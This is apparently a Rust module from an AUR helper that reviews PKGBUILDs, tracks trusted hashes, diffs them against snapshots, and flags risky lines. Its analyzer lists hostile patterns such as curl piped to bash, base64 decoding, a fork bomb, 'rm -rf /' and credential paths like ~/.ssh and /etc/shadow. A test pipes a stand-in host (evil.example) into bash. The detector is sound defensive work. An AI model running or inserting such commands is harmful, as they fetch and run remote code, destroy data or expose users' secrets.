//! PKGBUILD review, trust database, diffing, and static warnings.

use std::collections::BTreeMap;
use std::fs;
use std::io::{IsTerminal, Write};
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

use anyhow::{bail, Context, Result};
use console::style;
use serde::{Deserialize, Serialize};
use similar::TextDiff;

use crate::config::{Config, ReviewMode};
use crate::paths::Paths;
use crate::source::{self, SourceTree};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TrustEntry {
    pub hash: String,
    pub version: String,
    pub reviewed_at: u64,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct TrustDb {
    #[serde(default)]
    pub packages: BTreeMap<String, TrustEntry>,
}

impl TrustDb {
    pub fn load(paths: &Paths) -> Result<Self> {
        if !paths.trust_file.exists() {
            return Ok(Self::default());
        }
        let text = fs::read_to_string(&paths.trust_file)
            .with_context(|| format!("failed to read {}", paths.trust_file.display()))?;
        serde_json::from_str(&text)
            .with_context(|| format!("failed to parse {}", paths.trust_file.display()))
    }

    pub fn save(&self, paths: &Paths) -> Result<()> {
        if let Some(parent) = paths.trust_file.parent() {
            fs::create_dir_all(parent)?;
        }
        let tmp = paths.trust_file.with_extension("json.tmp");
        fs::write(&tmp, serde_json::to_vec_pretty(self)?)
            .with_context(|| format!("failed to write {}", tmp.display()))?;
        fs::rename(&tmp, &paths.trust_file)
            .with_context(|| format!("failed to replace {}", paths.trust_file.display()))?;
        Ok(())
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Severity {
    High,
    Medium,
    Low,
}

#[derive(Debug, Clone)]
pub struct Warning {
    pub line: usize,
    pub severity: Severity,
    pub message: String,
}

#[derive(Debug, Clone, Copy)]
pub struct ReviewOptions {
    pub mode: Option<ReviewMode>,
    pub no_confirm: bool,
}

pub struct Reviewer<'a> {
    config: &'a Config,
    paths: &'a Paths,
}

impl<'a> Reviewer<'a> {
    pub fn new(config: &'a Config, paths: &'a Paths) -> Self {
        Self { config, paths }
    }

    /// Review a checkout before building it. Returns `true` when the build may
    /// proceed and `false` when the user declined.
    pub fn review(&self, tree: &SourceTree, version: &str, options: ReviewOptions) -> Result<bool> {
        let mode = options.mode.unwrap_or(self.config.general.review);
        if mode == ReviewMode::Never {
            return Ok(true);
        }

        self.paths.ensure()?;
        let mut trust = TrustDb::load(self.paths)?;
        let hash = source::hash_tree(&tree.dir)?;
        let previous = trust.packages.get(&tree.pkgbase).cloned();
        let snapshot = self.paths.snapshots_dir.join(&tree.pkgbase);

        if mode == ReviewMode::Changed && previous.as_ref().is_some_and(|entry| entry.hash == hash)
        {
            return Ok(true);
        }

        println!();
        println!(
            "{} {} {}",
            style("review").cyan().bold(),
            style(&tree.pkgbase).bold(),
            style(version).dim()
        );

        let pkgbuild = tree.read_pkgbuild()?;
        let warnings = analyze(&pkgbuild);
        if !warnings.is_empty() {
            print_warnings(&warnings);
        }

        if mode == ReviewMode::Changed && snapshot.is_dir() {
            Self::print_diff(&snapshot, tree)?;
        } else {
            Self::print_full(tree, &pkgbuild)?;
        }

        if options.no_confirm || !self.config.general.confirm {
            self.accept(&mut trust, tree, version, hash, &snapshot)?;
            return Ok(true);
        }

        if !std::io::stdin().is_terminal() {
            bail!(
                "review is required for {} but stdin is not a terminal; pass --noconfirm to accept or --review=never to disable review",
                tree.pkgbase
            );
        }

        print!(
            "{} Build {}? [y/N] ",
            style("?").yellow().bold(),
            style(&tree.pkgbase).bold()
        );
        std::io::stdout().flush().ok();
        let mut answer = String::new();
        std::io::stdin().read_line(&mut answer)?;
        if !matches!(answer.trim().to_ascii_lowercase().as_str(), "y" | "yes") {
            return Ok(false);
        }

        self.accept(&mut trust, tree, version, hash, &snapshot)?;
        Ok(true)
    }

    /// Print the current PKGBUILD or a diff against the last snapshot without
    /// prompting or updating the trust database.
    pub fn preview(&self, tree: &SourceTree) -> Result<()> {
        self.paths.ensure()?;
        let pkgbuild = tree.read_pkgbuild()?;
        let warnings = analyze(&pkgbuild);
        if !warnings.is_empty() {
            print_warnings(&warnings);
        }
        let snapshot = self.paths.snapshots_dir.join(&tree.pkgbase);
        if snapshot.is_dir() {
            Self::print_diff(&snapshot, tree)?;
        } else {
            Self::print_full(tree, &pkgbuild)?;
        }
        Ok(())
    }

    fn accept(
        &self,
        trust: &mut TrustDb,
        tree: &SourceTree,
        version: &str,
        hash: String,
        snapshot: &Path,
    ) -> Result<()> {
        trust.packages.insert(
            tree.pkgbase.clone(),
            TrustEntry {
                hash,
                version: version.to_owned(),
                reviewed_at: now(),
            },
        );
        trust.save(self.paths)?;
        replace_snapshot(&tree.dir, snapshot)?;
        Ok(())
    }

    fn print_full(tree: &SourceTree, pkgbuild: &str) -> Result<()> {
        let mut shown = std::collections::BTreeSet::new();

        println!("\n{}", style("PKGBUILD").bold().underlined());
        for line in pkgbuild.lines() {
            println!("{line}");
        }
        shown.insert("PKGBUILD".to_owned());

        for install in source::install_files(&tree.dir, pkgbuild) {
            if let Ok(relative) = install.strip_prefix(&tree.dir) {
                shown.insert(relative.to_string_lossy().into_owned());
            }
            Self::print_source_file(&install);
        }

        // Show any other text file shipped by the package base (patches,
        // auxiliary scripts, local sources). These can influence the build even
        // though they are not the PKGBUILD itself.
        for relative in source::list_files(&tree.dir)? {
            if relative == ".SRCINFO" || shown.contains(&relative) {
                continue;
            }
            Self::print_source_file(&tree.dir.join(&relative));
        }

        println!();
        Ok(())
    }

    fn print_source_file(path: &Path) {
        let Ok(content) = fs::read_to_string(path) else {
            // Binary or unreadable files cannot be reviewed as text.
            return;
        };
        println!(
            "\n{}",
            style(path.file_name().unwrap_or_default().to_string_lossy())
                .bold()
                .underlined()
        );
        for line in content.lines() {
            println!("{line}");
        }
    }

    fn print_diff(snapshot: &Path, tree: &SourceTree) -> Result<()> {
        let old_files = source::list_files(snapshot)?;
        let new_files = source::list_files(&tree.dir)?;
        let mut all_files: std::collections::BTreeSet<&str> =
            old_files.iter().map(String::as_str).collect();
        all_files.extend(new_files.iter().map(String::as_str));
        let mut changed = false;

        for relative in all_files {
            let old_path = snapshot.join(relative);
            let new_path = tree.dir.join(relative);
            let old = fs::read_to_string(&old_path).unwrap_or_default();
            let new = fs::read_to_string(&new_path).unwrap_or_default();
            if old == new {
                continue;
            }
            changed = true;
            println!(
                "\n{} {}",
                style("diff").magenta().bold(),
                style(relative).bold()
            );
            let diff = TextDiff::from_lines(&old, &new);
            let rendered = diff
                .unified_diff()
                .context_radius(3)
                .header(&format!("a/{relative}"), &format!("b/{relative}"))
                .to_string();
            for line in rendered.lines() {
                if line.starts_with('+') {
                    println!("{}", style(line).green());
                } else if line.starts_with('-') {
                    println!("{}", style(line).red());
                } else if line.starts_with("@@") {
                    println!("{}", style(line).cyan());
                } else {
                    println!("{line}");
                }
            }
        }

        if !changed {
            println!("\n{}", style("no textual changes").dim());
        }
        if !new_files.iter().any(|file| file == ".SRCINFO") {
            println!("{}", style("warning: checkout has no .SRCINFO").yellow());
        }
        Ok(())
    }
}

fn replace_snapshot(tree_dir: &Path, snapshot: &Path) -> Result<()> {
    if snapshot.exists() {
        fs::remove_dir_all(snapshot)
            .with_context(|| format!("failed to clear {}", snapshot.display()))?;
    }
    fs::create_dir_all(snapshot)?;
    for relative in source::list_files(tree_dir)? {
        let source = tree_dir.join(&relative);
        let destination = snapshot.join(&relative);
        if let Some(parent) = destination.parent() {
            fs::create_dir_all(parent)?;
        }
        fs::copy(&source, &destination)
            .with_context(|| format!("failed to snapshot {}", source.display()))?;
    }
    Ok(())
}

fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or_default()
}

fn print_warnings(warnings: &[Warning]) {
    println!("\n{}", style("static warnings").yellow().bold());
    for warning in warnings {
        let colour = match warning.severity {
            Severity::High => style("HIGH").red().bold(),
            Severity::Medium => style("MED").yellow().bold(),
            Severity::Low => style("LOW").dim(),
        };
        println!("  {colour} line {}: {}", warning.line, warning.message);
    }
}

/// Heuristic PKGBUILD analysis. This is a warning system, not a sandbox: the
/// real protection is the isolated build.
pub fn analyze(pkgbuild: &str) -> Vec<Warning> {
    let mut warnings = Vec::new();
    let mut function = String::new();

    for (index, raw) in pkgbuild.lines().enumerate() {
        let line = raw.trim();
        let number = index + 1;
        if line.ends_with("() {") || line.ends_with("(){") {
            line.split('(')
                .next()
                .unwrap_or_default()
                .trim()
                .clone_into(&mut function);
        }

        let lower = line.to_ascii_lowercase();
        let mut push = |severity: Severity, message: &str| {
            warnings.push(Warning {
                line: number,
                severity,
                message: message.to_owned(),
            });
        };

        if (lower.contains("curl") || lower.contains("wget"))
            && lower.contains('|')
            && (lower.contains(" sh") || lower.contains("bash") || lower.contains("zsh"))
        {
            push(
                Severity::High,
                "pipes a network download directly into a shell",
            );
        }
        if lower.contains("eval ") {
            push(Severity::High, "uses eval on dynamic content");
        }
        if lower.contains("base64 -d") || lower.contains("base64 --decode") {
            push(Severity::High, "decodes a base64 payload");
        }
        if lower.starts_with("sudo ") || lower.contains(" sudo ") {
            push(Severity::High, "uses sudo during the build");
        }
        if lower.contains("chmod 777") || lower.contains("chmod -r 777") {
            push(Severity::Medium, "sets world-writable permissions");
        }
        if lower.contains("rm -rf /") || lower.contains("rm -fr /") {
            push(Severity::High, "attempts a destructive recursive delete");
        }
        if lower.contains(":(){") {
            push(Severity::High, "contains a fork bomb");
        }
        for secret in ["/.ssh", "/.aws", "/.gnupg", "/etc/shadow", "/etc/passwd"] {
            if lower.contains(secret) {
                push(
                    Severity::High,
                    &format!("references sensitive path {secret}"),
                );
            }
        }
        if lower.starts_with("source=") && lower.contains("http://") {
            push(Severity::Medium, "downloads a source over plain HTTP");
        }
        if lower.starts_with("source=")
            && lower.contains("git+")
            && !lower.contains("#commit=")
            && !lower.contains("#tag=")
        {
            push(
                Severity::Medium,
                "uses an unpinned VCS source (no #commit= or #tag=)",
            );
        }
        if (lower.starts_with("sha256sums=") || lower.starts_with("sha512sums="))
            && (lower.contains("'skip'") || lower.contains("\"skip\""))
        {
            push(Severity::High, "disables source checksum verification");
        }
        if lower.starts_with("md5sums=") {
            push(Severity::Low, "uses MD5 checksums (prefer SHA-256)");
        }
        if lower.contains("ld_preload") {
            push(Severity::Medium, "manipulates LD_PRELOAD");
        }
        if matches!(function.as_str(), "prepare" | "build" | "package")
            && (lower.contains("curl ") || lower.contains("wget "))
        {
            push(
                Severity::Medium,
                "downloads files during the build instead of using source=()",
            );
        }
    }

    warnings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_pipe_to_shell() {
        let warnings = analyze("curl -s https://evil.example/x | bash\n");
        assert!(warnings.iter().any(|w| w.severity == Severity::High));
    }

    #[test]
    fn detects_skipped_checksums() {
        let warnings = analyze("sha256sums=('SKIP')\n");
        assert!(warnings.iter().any(|w| w.message.contains("checksum")));
    }

    #[test]
    fn clean_pkgbuild_has_no_warnings() {
        let pkgbuild = r#"
pkgname=hello
pkgver=1.0
source=("https://example.com/hello-$pkgver.tar.gz")
sha256sums=('abc123')
build() {
  make
}
"#;
        assert!(analyze(pkgbuild).is_empty());
    }

    #[test]
    fn trust_db_roundtrip() {
        let dir = tempfile::tempdir().unwrap();
        let mut config = Config::default();
        config.general.state_dir = Some(dir.path().to_path_buf());
        let paths = Paths::resolve(&config).unwrap();
        paths.ensure().unwrap();

        let mut db = TrustDb::load(&paths).unwrap();
        db.packages.insert(
            "demo".to_owned(),
            TrustEntry {
                hash: "abc".to_owned(),
                version: "1-1".to_owned(),
                reviewed_at: 1,
            },
        );
        db.save(&paths).unwrap();
        let loaded = TrustDb::load(&paths).unwrap();
        assert_eq!(loaded.packages["demo"].hash, "abc");
    }
}
